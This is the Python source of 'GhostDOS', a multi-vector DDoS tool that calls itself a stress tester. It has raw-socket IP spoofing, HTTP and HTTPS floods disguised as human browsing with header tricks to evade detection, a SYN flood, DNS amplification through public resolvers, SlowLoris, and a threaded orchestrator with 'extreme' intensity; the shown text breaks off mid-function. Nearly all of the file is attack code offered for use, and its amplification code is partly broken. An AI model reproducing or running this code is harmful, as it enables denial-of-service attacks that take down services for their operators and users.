#!/usr/bin/env python3
"""
 ██████╗ ██╗  ██╗ ██████╗ ███████╗████████╗██████╗  ██████╗ ███████╗
██╔════╝ ██║  ██║██╔═══██╗██╔════╝╚══██╔══╝██╔══██╗██╔═══██╗██╔════╝
██║  ███╗███████║██║   ██║███████╗   ██║   ██║  ██║██║   ██║███████╗
██║   ██║██╔══██║██║   ██║╚════██║   ██║   ██║  ██║██║   ██║╚════██║
╚██████╔╝██║  ██║╚██████╔╝███████║   ██║   ██████╔╝╚██████╔╝███████║
 ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝   ╚═╝   ╚═════╝  ╚═════╝ ╚══════╝

GhostDOS - Advanced DDoS Stress Testing Tool
Version: 2.0 | Codename: "Phantom Surge"
Author: [REDACTED] | For Authorized Testing Only

Features:
• Advanced IP Spoofing with Geographic Distribution
• Human Behavior Mimicry (Real User Simulation)
• Multi-Protocol Attack Vectors
• Detection Evasion Techniques
• Real-time Analytics & Monitoring
• Randomized Attack Patterns
• Resource-Aware Throttling
"""

import os
import sys
import time
import socket
import random
import threading
import argparse
import ipaddress
import logging
import json
import struct
import select
import hashlib
import base64
import urllib.parse
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional, Tuple, Set
from concurrent.futures import ThreadPoolExecutor, as_completed
import ssl
import gzip
import zlib
from collections import deque, Counter
import dns.resolver
import numpy as np

# ============================================
# CONFIGURATION
# ============================================
class GhostConfig:
    """Advanced configuration for GhostDOS"""
    
    # Network Configuration
    MAX_PACKETS_PER_SECOND = 10000
    MAX_CONCURRENT_THREADS = 100
    SOCKET_TIMEOUT = 3
    CONNECTION_TIMEOUT = 10
    RECV_BUFFER_SIZE = 4096
    
    # Spoofing Configuration
    SPOOFING_MODES = ['random', 'geographic', 'sequential', 'cloud_providers']
    DEFAULT_SPOOF_MODE = 'geographic'
    
    # Geographic IP Ranges (CIDR blocks for major regions)
    GEO_IP_RANGES = {
        'us-east': ['23.0.0.0/8', '50.0.0.0/8', '104.0.0.0/8'],
        'us-west': ['24.0.0.0/8', '66.0.0.0/8', '208.0.0.0/8'],
        'europe': ['5.0.0.0/8', '31.0.0.0/8', '46.0.0.0/8', '77.0.0.0/8'],
        'asia': ['1.0.0.0/8', '14.0.0.0/8', '27.0.0.0/8', '58.0.0.0/8'],
        'cloud': [
            '3.0.0.0/8',        # AWS
            '13.0.0.0/8',       # Azure
            '34.0.0.0/8',       # Google Cloud
            '52.0.0.0/8',       # AWS
            '104.0.0.0/8'       # DigitalOcean
        ]
    }
    
    # Protocol Configuration
    PROTOCOLS = {
        'http': 80,
        'https': 443,
        'udp': 53,
        'tcp_syn': 80,
        'slowloris': 80,
        'dns_amplification': 53,
        'ntp_amplification': 123,
        'memcache_amplification': 11211
    }
    
    # Human Behavior Simulation
    USER_AGENTS = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0',
    ]
    
    # Referrer URLs for realism
    REFERRERS = [
        'https://www.google.com/',
        'https://www.bing.com/',
        'https://search.yahoo.com/',
        'https://duckduckgo.com/',
        'https://www.reddit.com/',
        'https://news.ycombinator.com/',
        'https://twitter.com/',
        'https://www.facebook.com/',
        'https://www.linkedin.com/',
    ]
    
    # Popular search queries
    SEARCH_QUERIES = [
        'latest news', 'weather forecast', 'crypto prices', 'stock market',
        'how to learn python', 'best restaurants near me', 'movie showtimes',
        'covid updates', 'sports scores', 'tech news', 'gaming reviews'
    ]
    
    # Request paths for HTTP attacks
    REQUEST_PATHS = [
        '/', '/index.html', '/home', '/about', '/contact', '/products',
        '/services', '/blog', '/news', '/api/v1/data', '/wp-admin',
        '/login', '/register', '/search', '/cart', '/checkout'
    ]
    
    # File extensions for realism
    FILE_EXTENSIONS = ['.html', '.php', '.js', '.css', '.jpg', '.png', '.gif', '.pdf', '.xml', '.json']
    
    # Attack patterns (mimic real traffic patterns)
    TRAFFIC_PATTERNS = {
        'normal': {'min_delay': 0.1, 'max_delay': 2.0, 'burst_size': 1},
        'surge': {'min_delay': 0.01, 'max_delay': 0.5, 'burst_size': 10},
        'slow_drip': {'min_delay': 5.0, 'max_delay': 30.0, 'burst_size': 1},
        'pulse': {'min_delay': 0.05, 'max_delay': 1.0, 'burst_size': 50}
    }
    
    # DNS Records for amplification
    DNS_QUERIES = [
        ('ANY', 'google.com'),
        ('A', 'cloudflare.com'),
        ('AAAA', 'facebook.com'),
        ('MX', 'yahoo.com'),
        ('TXT', 'microsoft.com'),
        ('NS', 'amazon.com'),
    ]
    
    # Amplification payloads
    NTP_MONLIST = '\x17\x00\x02\x2a' + '\x00' * 40
    MEMCACHE_STATS = b'stats\r\n'
    
    # Output directories
    BASE_DIR = Path(__file__).parent.absolute()
    LOG_DIR = BASE_DIR / "ghost_logs"
    REPORT_DIR = BASE_DIR / "ghost_reports"
    CONFIG_DIR = BASE_DIR / "ghost_configs"
    
    # Performance monitoring
    STATS_INTERVAL = 5  # seconds
    
    # Evasion techniques
    ENABLE_TLS = True
    USE_GZIP = True
    RANDOMIZE_CASE = True
    ADD_JUNK_HEADERS = True
    
    @staticmethod
    def init_directories():
        """Create necessary directories"""
        for directory in [GhostConfig.LOG_DIR, GhostConfig.REPORT_DIR, GhostConfig.CONFIG_DIR]:
            directory.mkdir(exist_ok=True, parents=True)

# ============================================
# LOGGING SETUP
# ============================================
def setup_logging(verbose=False):
    """Configure logging system"""
    log_level = logging.DEBUG if verbose else logging.INFO
    
    # Create log filename with timestamp
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    log_file = GhostConfig.LOG_DIR / f"ghostdos_{timestamp}.log"
    
    logging.basicConfig(
        level=log_level,
        format='%(asctime)s | %(levelname)-8s | %(threadName)-12s | %(message)s',
        datefmt='%Y-%m-%d %H:%M:%S',
        handlers=[
            logging.FileHandler(log_file),
            logging.StreamHandler()
        ]
    )
    
    logger = logging.getLogger('GhostDOS')
    logger.info(f"GhostDOS initialized - Log file: {log_file}")
    return logger

# ============================================
# IP SPOOFING ENGINE
# ============================================
class IPSpoofer:
    """Advanced IP spoofing with geographic distribution"""
    
    def __init__(self, mode='geographic'):
        self.mode = mode
        self.ip_cache = {}
        self.regional_ips = self._load_regional_ips()
        self.sequential_counter = 0
        
    def _load_regional_ips(self) -> Dict[str, List[str]]:
        """Load and cache IP ranges for each region"""
        regional_ips = {}
        
        for region, cidr_list in GhostConfig.GEO_IP_RANGES.items():
            ips = []
            for cidr in cidr_list:
                network = ipaddress.ip_network(cidr)
                # Generate sample IPs from each network
                for _ in range(min(100, network.num_addresses)):
                    ip = str(network[random.randint(0, network.num_addresses - 1)])
                    ips.append(ip)
            regional_ips[region] = ips
        
        return regional_ips
    
    def generate_spoofed_ip(self, target_ip: str = None) -> str:
        """Generate a spoofed IP address based on selected mode"""
        
        if self.mode == 'random':
            # Completely random IP
            return self._random_ip()
        
        elif self.mode == 'geographic':
            # Geographic distribution (mimic real user distribution)
            regions = list(self.regional_ips.keys())
            weights = [0.35, 0.25, 0.20, 0.15, 0.05]  # US-heavy distribution
            region = random.choices(regions, weights=weights, k=1)[0]
            return random.choice(self.regional_ips[region])
        
        elif self.mode == 'sequential':
            # Sequential IPs from cloud ranges
            cloud_ips = self.regional_ips['cloud']
            ip = cloud_ips[self.sequential_counter % len(cloud_ips)]
            self.sequential_counter += 1
            return ip
        
        elif self.mode == 'cloud_providers':
            # Only use cloud provider IPs
            return random.choice(self.regional_ips['cloud'])
        
        else:
            # Fallback to random
            return self._random_ip()
    
    def _random_ip(self) -> str:
        """Generate a random valid public IP"""
        while True:
            # Generate random IP in public ranges
            first_octet = random.randint(1, 223)
            
            # Avoid private, multicast, reserved ranges
            if first_octet == 10 or (172 <= first_octet <= 172) or first_octet == 192:
                continue
            
            ip = f"{first_octet}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
            
            # Validate it's a public IP
            try:
                ip_obj = ipaddress.ip_address(ip)
                if not ip_obj.is_private and not ip_obj.is_multicast and not ip_obj.is_reserved:
                    return ip
            except:
                continue
    
    def get_spoofed_mac(self) -> str:
        """Generate random MAC address"""
        return ':'.join(['{:02x}'.format(random.randint(0, 255)) for _ in range(6)])
    
    def randomize_source_port(self) -> int:
        """Generate random source port"""
        return random.randint(1024, 65535)

# ============================================
# HUMAN BEHAVIOR SIMULATOR
# ============================================
class HumanBehaviorSimulator:
    """Simulate realistic human browsing behavior"""
    
    def __init__(self):
        self.session_cookies = {}
        self.referrer_chain = deque(maxlen=5)
        self.user_agent = random.choice(GhostConfig.USER_AGENTS)
        self.browser_fingerprint = self._generate_browser_fingerprint()
        
    def _generate_browser_fingerprint(self) -> Dict:
        """Generate realistic browser fingerprint"""
        return {
            'user_agent': self.user_agent,
            'accept_language': random.choice(['en-US,en;q=0.9', 'en-GB,en;q=0.8', 'fr-FR,fr;q=0.7']),
            'accept_encoding': 'gzip, deflate, br',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'connection': random.choice(['keep-alive', 'close']),
            'upgrade_insecure_requests': '1',
            'cache_control': random.choice(['max-age=0', 'no-cache']),
            'sec_fetch_site': random.choice(['same-origin', 'cross-site']),
            'sec_fetch_mode': random.choice(['navigate', 'cors']),
            'sec_fetch_user': '?1',
            'sec_fetch_dest': random.choice(['document', 'empty']),
        }
    
    def generate_session_id(self) -> str:
        """Generate random session ID"""
        return base64.urlsafe_b64encode(os.urandom(24)).decode()[:-2]
    
    def generate_cookies(self) -> str:
        """Generate realistic cookies"""
        cookies = []
        
        # Common tracking cookies
        common_cookies = {
            '_ga': f'GA1.1.{random.randint(1000000000, 9999999999)}.{random.randint(1000000000, 9999999999)}',
            '_gid': f'GA1.1.{random.randint(1000000000, 9999999999)}.{random.randint(1000000000, 9999999999)}',
            'sessionid': self.generate_session_id(),
            'csrftoken': base64.urlsafe_b64encode(os.urandom(32)).decode()[:-2],
            'uid': str(random.randint(1000000, 9999999)),
        }
        
        for name, value in common_cookies.items():
            cookies.append(f"{name}={value}")
        
        return '; '.join(cookies)
    
    def get_referrer(self) -> str:
        """Get realistic referrer URL"""
        if self.referrer_chain and random.random() > 0.3:
            return random.choice(list(self.referrer_chain))
        
        referrer = random.choice(GhostConfig.REFERRERS)
        if 'search' in referrer:
            query = random.choice(GhostConfig.SEARCH_QUERIES)
            referrer = f"{referrer}search?q={urllib.parse.quote(query)}"
        
        self.referrer_chain.append(referrer)
        return referrer
    
    def simulate_think_time(self) -> float:
        """Simulate human reading/thinking time"""
        # Bimodal distribution: quick clicks vs reading time
        if random.random() < 0.7:
            # Quick navigation (1-5 seconds)
            return random.uniform(1.0, 5.0)
        else:
            # Reading time (10-60 seconds)
            return random.uniform(10.0, 60.0)
    
    def generate_realistic_path(self, base_path: str = '/') -> str:
        """Generate realistic URL path"""
        path = base_path
        
        # Sometimes add query parameters
        if random.random() < 0.4:
            params = {}
            param_count = random.randint(1, 3)
            for i in range(param_count):
                param_name = random.choice(['id', 'page', 'sort', 'filter', 'search'])
                param_value = random.choice(['123', 'newest', 'popular', 'price-low', random.choice(GhostConfig.SEARCH_QUERIES)])
                params[param_name] = param_value
            
            query_string = '&'.join([f"{k}={urllib.parse.quote(v)}" for k, v in params.items()])
            path = f"{path}?{query_string}"
        
        # Sometimes add fragments
        if random.random() < 0.2:
            path = f"{path}#{random.choice(['section1', 'comments', 'top', 'related'])}"
        
        return path

# ============================================
# PROTOCOL ATTACK MODULES
# ============================================
class AttackModule:
    """Base class for all attack modules"""
    
    def __init__(self, target_host: str, target_port: int, logger):
        self.target_host = target_host
        self.target_port = target_port
        self.logger = logger
        self.spoofer = IPSpoofer()
        self.human_sim = HumanBehaviorSimulator()
        self.packets_sent = 0
        self.bytes_sent = 0
        self.start_time = time.time()
    
    def send_packet(self, packet: bytes, protocol: str = 'tcp') -> bool:
        """Send packet with spoofed source"""
        try:
            src_ip = self.spoofer.generate_spoofed_ip()
            src_port = self.spoofer.randomize_source_port()
            
            if protocol == 'udp':
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
                
                # Build IP header manually for spoofing
                ip_header = self._build_ip_header(src_ip, self.target_host, len(packet))
                udp_header = self._build_udp_header(src_port, self.target_port, len(packet))
                
                # Raw socket for full control
                raw_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
                raw_sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                
                packet = ip_header + udp_header + packet
                raw_sock.sendto(packet, (self.target_host, self.target_port))
                raw_sock.close()
                
            else:  # TCP
                # Raw TCP spoofing is complex, using normal socket with proxy-like behavior
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(GhostConfig.SOCKET_TIMEOUT)
                
                # Connect with timeout
                sock.connect((self.target_host, self.target_port))
                sock.send(packet)
                sock.close()
            
            self.packets_sent += 1
            self.bytes_sent += len(packet)
            return True
            
        except Exception as e:
            self.logger.debug(f"Packet send error: {e}")
            return False
    
    def _build_ip_header(self, src_ip: str, dst_ip: str, data_len: int) -> bytes:
        """Build IP header for raw socket"""
        # Simplified IP header
        ip_ver = 4
        ip_ihl = 5
        ip_tos = 0
        ip_tot_len = 20 + data_len
        ip_id = random.randint(0, 65535)
        ip_frag_off = 0
        ip_ttl = 255
        ip_proto = socket.IPPROTO_UDP
        ip_check = 0
        
        ip_header = struct.pack('!BBHHHBBH4s4s',
            (ip_ver << 4) + ip_ihl,
            ip_tos,
            ip_tot_len,
            ip_id,
            ip_frag_off,
            ip_ttl,
            ip_proto,
            ip_check,
            socket.inet_aton(src_ip),
            socket.inet_aton(dst_ip)
        )
        
        return ip_header
    
    def _build_udp_header(self, src_port: int, dst_port: int, data_len: int) -> bytes:
        """Build UDP header"""
        udp_len = 8 + data_len
        udp_check = 0
        
        udp_header = struct.pack('!HHHH',
            src_port,
            dst_port,
            udp_len,
            udp_check
        )
        
        return udp_header
    
    def get_stats(self) -> Dict:
        """Get attack statistics"""
        elapsed = time.time() - self.start_time
        return {
            'packets_sent': self.packets_sent,
            'bytes_sent': self.bytes_sent,
            'duration': elapsed,
            'packets_per_second': self.packets_sent / elapsed if elapsed > 0 else 0,
            'bytes_per_second': self.bytes_sent / elapsed if elapsed > 0 else 0,
        }

class HTTPFlood(AttackModule):
    """HTTP/HTTPS flood attack with human-like behavior"""
    
    def __init__(self, target_host: str, target_port: int, use_ssl: bool, logger):
        super().__init__(target_host, target_port, logger)
        self.use_ssl = use_ssl
        self.session_cookies = None
        
    def generate_http_request(self) -> bytes:
        """Generate realistic HTTP request"""
        method = random.choice(['GET', 'POST', 'HEAD'])
        path = self.human_sim.generate_realistic_path(random.choice(GhostConfig.REQUEST_PATHS))
        
        # Headers
        headers = self.human_sim.browser_fingerprint.copy()
        headers['Host'] = self.target_host
        headers['Referer'] = self.human_sim.get_referrer()
        
        # Add cookies if we have them
        if self.session_cookies or random.random() < 0.6:
            if not self.session_cookies:
                self.session_cookies = self.human_sim.generate_cookies()
            headers['Cookie'] = self.session_cookies
        
        # Add random headers for evasion
        if GhostConfig.ADD_JUNK_HEADERS:
            headers.update(self._generate_junk_headers())
        
        # Build request
        request_line = f"{method} {path} HTTP/1.1\r\n"
        header_lines = '\r\n'.join([f"{k}: {v}" for k, v in headers.items()])
        
        request = request_line + header_lines + "\r\n\r\n"
        
        # For POST requests, add some data
        if method == 'POST' and random.random() < 0.3:
            post_data = self._generate_post_data()
            request = request_line + header_lines + f"\r\nContent-Length: {len(post_data)}\r\n\r\n{post_data}"
        
        # Randomize case for evasion
        if GhostConfig.RANDOMIZE_CASE:
            request = self._randomize_case(request)
        
        return request.encode()
    
    def _generate_junk_headers(self) -> Dict:
        """Generate random junk headers for evasion"""
        junk_headers = {}
        
        junk_pool = [
            ('X-Forwarded-For', self.spoofer.generate_spoofed_ip()),
            ('X-Real-IP', self.spoofer.generate_spoofed_ip()),
            ('CF-Connecting-IP', self.spoofer.generate_spoofed_ip()),
            ('X-Request-ID', hashlib.md5(os.urandom(16)).hexdigest()),
            ('X-Correlation-ID', hashlib.sha256(os.urandom(16)).hexdigest()),
            ('X-Client-Version', f'{random.randint(1,10)}.{random.randint(0,99)}.{random.randint(0,999)}'),
            ('X-Requested-With', random.choice(['XMLHttpRequest', 'Fetch', ''])),
            ('X-API-Key', hashlib.sha1(os.urandom(16)).hexdigest()),
        ]
        
        # Add 2-4 random junk headers
        for _ in range(random.randint(2, 4)):
            header, value = random.choice(junk_pool)
            junk_headers[header] = value
        
        return junk_headers
    
    def _generate_post_data(self) -> str:
        """Generate realistic POST data"""
        data_types = [
            {'username': f'user{random.randint(1000,9999)}', 'password': f'pass{random.randint(1000,9999)}'},
            {'email': f'user{random.randint(1000,9999)}@example.com', 'newsletter': 'true'},
            {'search': random.choice(GhostConfig.SEARCH_QUERIES), 'filter': 'recent'},
            {'comment': f'This is a test comment {random.randint(1,100)}', 'rating': str(random.randint(1,5))},
            {'product_id': str(random.randint(1000,9999)), 'quantity': str(random.randint(1,5))}
        ]
        
        data = random.choice(data_types)
        
        # Randomly choose form encoding
        if random.random() < 0.5:
            # URL encoded
            return '&'.join([f"{k}={urllib.parse.quote(v)}" for k, v in data.items()])
        else:
            # JSON
            return json.dumps(data)
    
    def _randomize_case(self, text: str) -> str:
        """Randomly change case of headers for evasion"""
        lines = text.split('\r\n')
        randomized_lines = []
        
        for line in lines:
            if ': ' in line:
                header, value = line.split(': ', 1)
                # Randomly change header case
                if random.random() < 0.3:
                    header = ''.join([c.upper() if random.random() < 0.5 else c.lower() for c in header])
                randomized_lines.append(f"{header}: {value}")
            else:
                randomized_lines.append(line)
        
        return '\r\n'.join(randomized_lines)
    
    def execute(self, duration: int = 60):
        """Execute HTTP flood attack"""
        self.logger.info(f"Starting HTTP flood on {self.target_host}:{self.target_port} (SSL: {self.use_ssl})")
        
        end_time = time.time() + duration
        pattern = random.choice(list(GhostConfig.TRAFFIC_PATTERNS.values()))
        
        while time.time() < end_time:
            try:
                # Burst mode
                for _ in range(pattern['burst_size']):
                    request = self.generate_http_request()
                    
                    if self.use_ssl:
                        success = self._send_https(request)
                    else:
                        success = self.send_packet(request, 'tcp')
                    
                    if success:
                        self.logger.debug(f"Sent HTTP request to {self.target_host}")
                
                # Human-like delay
                delay = random.uniform(pattern['min_delay'], pattern['max_delay'])
                time.sleep(delay)
                
            except KeyboardInterrupt:
                break
            except Exception as e:
                self.logger.error(f"HTTP flood error: {e}")
                time.sleep(1)
    
    def _send_https(self, request: bytes) -> bool:
        """Send HTTPS request"""
        try:
            # Create SSL context
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            
            # Create socket and wrap with SSL
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(GhostConfig.CONNECTION_TIMEOUT)
            
            ssl_sock = context.wrap_socket(sock, server_hostname=self.target_host)
            ssl_sock.connect((self.target_host, self.target_port))
            
            ssl_sock.send(request)
            
            # Optionally read response
            if random.random() < 0.2:  # Sometimes read response like real browser
                try:
                    response = ssl_sock.recv(GhostConfig.RECV_BUFFER_SIZE)
                    self.logger.debug(f"Got response: {len(response)} bytes")
                except socket.timeout:
                    pass
            
            ssl_sock.close()
            return True
            
        except Exception as e:
            self.logger.debug(f"HTTPS send error: {e}")
            return False

class SYNFlood(AttackModule):
    """TCP SYN flood attack"""
    
    def execute(self, duration: int = 60):
        """Execute SYN flood attack"""
        self.logger.info(f"Starting SYN flood on {self.target_host}:{self.target_port}")
        
        end_time = time.time() + duration
        
        while time.time() < end_time:
            try:
                # Create raw socket for SYN packets
                raw_socket = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                raw_socket.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                
                # Generate spoofed SYN packet
                syn_packet = self._create_syn_packet()
                raw_socket.sendto(syn_packet, (self.target_host, self.target_port))
                raw_socket.close()
                
                self.packets_sent += 1
                self.bytes_sent += len(syn_packet)
                
                # Rate limiting
                time.sleep(0.001)  # 1000 packets/second max
                
            except PermissionError:
                self.logger.error("Need root privileges for raw socket SYN flood!")
                break
            except Exception as e:
                self.logger.debug(f"SYN flood error: {e}")
                time.sleep(0.1)
    
    def _create_syn_packet(self) -> bytes:
        """Create TCP SYN packet with spoofed source"""
        # This is a simplified version - real implementation needs proper TCP/IP headers
        src_ip = self.spoofer.generate_spoofed_ip()
        src_port = self.spoofer.randomize_source_port()
        
        # IP header
        ip_header = self._build_ip_header(src_ip, self.target_host, 20)
        
        # TCP header (SYN flag)
        tcp_header = struct.pack('!HHLLBBHHH',
            src_port,                    # Source port
            self.target_port,            # Destination port
            random.randint(0, 4294967295), # Sequence number
            0,                           # Ack number
            5 << 4,                      # Data offset
            0x02,                        # SYN flag
            65535,                       # Window size
            0,                           # Checksum
            0                            # Urgent pointer
        )
        
        return ip_header + tcp_header

class DNSAmplification(AttackModule):
    """DNS amplification attack"""
    
    def execute(self, duration: int = 60):
        """Execute DNS amplification attack"""
        self.logger.info(f"Starting DNS amplification on {self.target_host}:{self.target_port}")
        
        end_time = time.time() + duration
        
        # Get open DNS resolvers for amplification
        dns_resolvers = self._get_dns_resolvers()
        
        while time.time() < end_time:
            try:
                for resolver in random.sample(dns_resolvers, min(3, len(dns_resolvers))):
                    # Spoof source IP to target
                    src_ip = self.target_host
                    src_port = 53
                    
                    # Create DNS query
                    query_type, query_name = random.choice(GhostConfig.DNS_QUERIES)
                    dns_query = self._create_dns_query(query_name, query_type)
                    
                    # Send to resolver with spoofed source
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    sock.sendto(dns_query, (resolver, 53))
                    sock.close()
                    
                    self.packets_sent += 1
                    self.bytes_sent += len(dns_query)
                
                time.sleep(0.01)  # Rate limiting
                
            except Exception as e:
                self.logger.debug(f"DNS amplification error: {e}")
                time.sleep(0.1)
    
    def _get_dns_resolvers(self) -> List[str]:
        """Get list of open DNS resolvers"""
        # Common public DNS resolvers
        return [
            '8.8.8.8',          # Google
            '8.8.4.4',          # Google
            '1.1.1.1',          # Cloudflare
            '1.0.0.1',          # Cloudflare
            '9.9.9.9',          # Quad9
            '208.67.222.222',   # OpenDNS
            '208.67.220.220',   # OpenDNS
        ]
    
    def _create_dns_query(self, domain: str, qtype: str) -> bytes:
        """Create DNS query packet"""
        # Simplified DNS query
        transaction_id = random.randint(0, 65535)
        flags = 0x0100  # Standard query
        questions = 1
        answer_rrs = 0
        authority_rrs = 0
        additional_rrs = 0
        
        # DNS header
        header = struct.pack('!HHHHHH',
            transaction_id,
            flags,
            questions,
            answer_rrs,
            authority_rrs,
            additional_rrs
        )
        
        # Encode domain name
        qname = b''
        for part in domain.split('.'):
            qname += struct.pack('B', len(part)) + part.encode()
        qname += b'\x00'
        
        # Query type
        type_map = {'A': 1, 'AAAA': 28, 'MX': 15, 'TXT': 16, 'ANY': 255, 'NS': 2}
        qtype_val = type_map.get(qtype, 1)
        qclass = 1  # IN class
        
        question = qname + struct.pack('!HH', qtype_val, qclass)
        
        return header + question

class SlowLoris(AttackModule):
    """SlowLoris attack - slow HTTP connections"""
    
    def __init__(self, target_host: str, target_port: int, logger):
        super().__init__(target_host, target_port, logger)
        self.connections = []
        
    def execute(self, duration: int = 60):
        """Execute SlowLoris attack"""
        self.logger.info(f"Starting SlowLoris on {self.target_host}:{self.target_port}")
        
        end_time = time.time() + duration
        
        # Create initial connections
        num_connections = min(1000, GhostConfig.MAX_CONCURRENT_THREADS)
        
        for i in range(num_connections):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(GhostConfig.CONNECTION_TIMEOUT)
                sock.connect((self.target_host, self.target_port))
                
                # Send partial request
                request = f"GET /{random.choice(GhostConfig.REQUEST_PATHS)} HTTP/1.1\r\n"
                request += f"Host: {self.target_host}\r\n"
                request += "User-Agent: Mozilla/5.0\r\n"
                request += "Content-Length: 1000000\r\n"  # Large content length
                request += "\r\n"
                
                sock.send(request.encode())
                self.connections.append(sock)
                
                self.logger.debug(f"Created connection {i+1}/{num_connections}")
                
            except Exception as e:
                self.logger.debug(f"Connection error: {e}")
        
        self.logger.info(f"Maintaining {len(self.connections)} connections")
        
        # Keep connections alive with partial data
        while time.time() < end_time and self.connections:
            try:
                # Send keep-alive headers periodically
                for sock in self.connections[:]:  # Copy list
                    try:
                        # Send partial data
                        keep_alive = f"X-a: {random.randint(1, 1000)}\r\n"
                        sock.send(keep_alive.encode())
                        
                        # Randomly read a bit
                        if random.random() < 0.1:
                            sock.settimeout(1)
                            try:
                                data = sock.recv(1024)
                                if not data:  # Connection closed
                                    self.connections.remove(sock)
                                    sock.close()
                            except socket.timeout:
                                pass
                            except:
                                self.connections.remove(sock)
                                sock.close()
                        
                    except:
                        # Connection died
                        self.connections.remove(sock)
                        sock.close()
                
                # Maintain connection count
                while len(self.connections) < num_connections * 0.8:  # Keep at least 80%
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(GhostConfig.CONNECTION_TIMEOUT)
                        sock.connect((self.target_host, self.target_port))
                        
                        request = f"GET /{random.choice(GhostConfig.REQUEST_PATHS)} HTTP/1.1\r\n"
                        request += f"Host: {self.target_host}\r\n"
                        sock.send(request.encode())
                        
                        self.connections.append(sock)
                    except:
                        break
                
                # Slow sending rate (characteristic of SlowLoris)
                time.sleep(random.uniform(10, 30))
                
            except KeyboardInterrupt:
                break
            except Exception as e:
                self.logger.error(f"SlowLoris error: {e}")
                time.sleep(5)
        
        # Cleanup
        for sock in self.connections:
            try:
                sock.close()
            except:
                pass

# ============================================
# ATTACK ORCHESTRATOR
# ============================================
class AttackOrchestrator:
    """Orchestrate multiple attack vectors"""
    
    def __init__(self, target: str, duration: int, intensity: str, logger):
        self.target = target
        self.duration = duration
        self.intensity = intensity
        self.logger = logger
        self.stats = {
            'total_packets': 0,
            'total_bytes': 0,
            'start_time': time.time(),
            'attacks': []
        }
        
        # Parse target
        self.target_host, self.target_port = self._parse_target(target)
        
        # Set intensity levels
        self.intensity_levels = {
            'low': {'threads': 10, 'pps': 100},
            'medium': {'threads': 50, 'pps': 1000},
            'high': {'threads': 200, 'pps': 5000},
            'extreme': {'threads': 500, 'pps': 10000}
        }
        
    def _parse_target(self, target: str) -> Tuple[str, int]:
        """Parse target into host and port"""
        if '://' in target:
            target = target.split('://')[1]
        
        if ':' in target:
            host, port = target.split(':')
            port = int(port)
        else:
            host = target
            port = 80  # Default HTTP
        
        return host, port
    
    def select_attack_vector(self) -> AttackModule:
        """Select random attack vector based on target port"""
        # Determine protocol based on port
        if self.target_port == 443:
            return HTTPFlood(self.target_host, self.target_port, True, self.logger)
        elif self.target_port == 53:
            return DNSAmplification(self.target_host, self.target_port, self.logger)
        elif self.target_port == 80:
            # Randomly choose between HTTP flood and SlowLoris
            if random.random() < 0.7:
                return HTTPFlood(self.target_host, self.target_port, False, self.logger)
            else:
                return SlowLoris(self.target_host, self.target_port, self.logger)
        else:
            # For other ports, use SYN flood or HTTP
            if random.random() < 0.5:
                return SYNFlood(self.target_host, self.target_port, self.logger)
            else:
                return HTTPFlood(self.target_host, self.target_port, False, self.logger)
    
    def execute_mixed_attack(self):
        """Execute mixed attack strategy"""
        self.logger.info(f"Starting mixed attack on {self.target} for {self.duration}s")
        self.logger.info(f"Intensity: {self.intensity}")
        
        intensity = self.intensity_levels.get(self.intensity, self.intensity_levels['medium'])
        num_threads = intensity['threads']
        
        # Create attack threads
        with ThreadPoolExecutor(max_workers=num_threads) as executor:
            futures = []
            
            for i in range(num_threads):
                attack = self.select_attack_vector()
                future = executor.submit(attack.execute, self.duration)
                futures.append((future, attack))
            
            # Monitor progress
            start_time = time.time()
            end_time = start_time + self.duration
            
            while time.time() < end_time:
                try:
                    # Print stats every STATS_INTERVAL seconds
                    time.sleep(GhostConfig.STATS_INTERVAL)
                    
                    # Collect stats from all attacks
                    total_packets = 0
                    total_bytes = 0
                    active_attacks = 0
                    
                    for future, attack in futures:
                        if not future.done():
                            active_attacks += 1
                            stats = attack.get_stats()
                            total_packets += stats['packets_sent']
                            total_bytes += stats['bytes_sent']
                    
                    elapsed = time.time() - start_time
                    pps = total_packets / elapsed if elapsed > 0 else 0
                    bps = total_bytes / elapsed if elapsed > 0 else 0
                    
                    self.logger.info(
                        f"Progress: {elapsed:.1f}s | "
                        f"Active: {active_attacks}/{num_threads} | "
                        f"Packets: {total_packets} ({pps:.1f}/s) | "
                        f"Bytes: {total_bytes/1024/1024:.1f}MB ({bps/1024/1024:.1f}MB/s)"
                    )
                    
                except KeyboardInterrupt:
                    self.logger.warning("Attack interrupted by user")
                    break
                except Exception as e:
                    self.logger.error(f"Monitor error: {e}")
        
        # Final stats
        self._generate_final_report(futures)
    
    def _generate_final_report(self, futures):
        """Generate final attack report"""
        total_stats = {
            'packets_sent': 0,
